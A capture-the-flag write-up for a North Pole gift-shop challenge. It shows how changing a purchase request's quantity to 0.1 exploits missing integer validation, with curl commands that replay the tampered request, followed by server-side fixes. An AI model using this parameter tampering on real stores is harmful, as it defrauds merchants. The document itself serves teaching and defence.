# Present Picker — Write-up

## Challenge overview

Present Picker is the North Pole's internal gift shop. The player begins signed in as workshop gift coordinator Holly Evergreen with a balance of 300 candy canes. Most catalogue products are affordable, but the objective is to purchase the limited-edition **North Star Express**, which costs 1,000 candy canes, and recover the collector delivery code from its receipt.

## Initial enumeration

Open the challenge and review the catalogue. The header confirms the available balance is 300 candy canes. The final catalogue product is the North Star Express, priced at 1,000.

Selecting **Choose gift** opens its purchase dialog. The quantity control has these client-side restrictions:

```html
<input name="quantity" type="number" min="1" max="10" step="1" value="1">
```

Submitting the normal request with a quantity of `1` fails with:

```text
You do not have enough candy canes for this order.
```

The browser controls are not a security boundary. The submitted request can be inspected and modified with an intercepting proxy, browser developer tools, or a command-line HTTP client.

## Vulnerability discovery

The purchase request contains three important form values:

```http
POST /purchase.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

csrf_token=<session-token>&product_id=8&quantity=1
```

Although the HTML control requests whole numbers, the server converts any positive numeric quantity to a floating-point number. It does not verify that the value is an integer. The order total is then calculated as:

```text
unit price × submitted quantity
```

The fulfilment code treats every successful order as one complete physical item regardless of the fractional quantity used for pricing. This mismatch is a business-logic vulnerability.

## Exploitation

Intercept the North Star Express purchase request and change only the quantity:

```diff
- quantity=1
+ quantity=0.1
```

Forward the modified request. The server calculates:

```text
1,000 × 0.1 = 100 candy canes
```

That total is within the player's 300-candy-cane balance, so the order succeeds.

The following archived request sequence reproduces the browser interaction. `$TARGET` represents the challenge origin used during the event. First, request the catalogue, save the session cookie, and extract the CSRF token:

```bash
curl -s -c cookies.txt $TARGET/ -o catalogue.html
token=$(sed -n 's/.*name="csrf_token" value="\([a-f0-9]*\)".*/\1/p' catalogue.html | head -n 1)
```

Then submit the altered quantity while preserving the same cookie:

```bash
curl -s -L -b cookies.txt -c cookies.txt \
  -d "csrf_token=${token}&product_id=8&quantity=0.1" \
  $TARGET/purchase.php
```

The response is the completed order receipt. It shows:

```text
North Star Express
Requested quantity: 0.10
Candy canes charged: 100
```

## Flag

The successful North Star Express receipt contains a **Collector delivery code** panel. That code is the flag; its literal value is intentionally omitted here.

The order also appears under **My orders**, where its receipt can be reopened.

## Why the vulnerability exists

The application relies on the browser's `min`, `max`, and `step` attributes to present a whole-number quantity selector. Those attributes improve the user interface but can be bypassed because a player controls the HTTP request.

On the server, `parseQuantity()` checks that the value is numeric, positive, finite, and no greater than ten. It does not enforce an integer type or verify that the quantity represents a whole, fulfilable unit. `calculateTotal()` therefore accepts `0.1`, while the stock and fulfilment logic still remove and award one complete item.

## Production prevention

A production application should define and enforce quantity rules on the server. For indivisible products, the backend should accept only canonical positive integers, for example by validating with `FILTER_VALIDATE_INT`, enforcing the allowed range, and rejecting decimal or exponent notation.

Pricing and fulfilment should also use the same validated quantity. Monetary values should be represented as integers in the smallest currency unit rather than floating-point values. Finally, automated tests should cover boundary inputs such as zero, negative numbers, decimals, exponent notation, and values outside the permitted range.
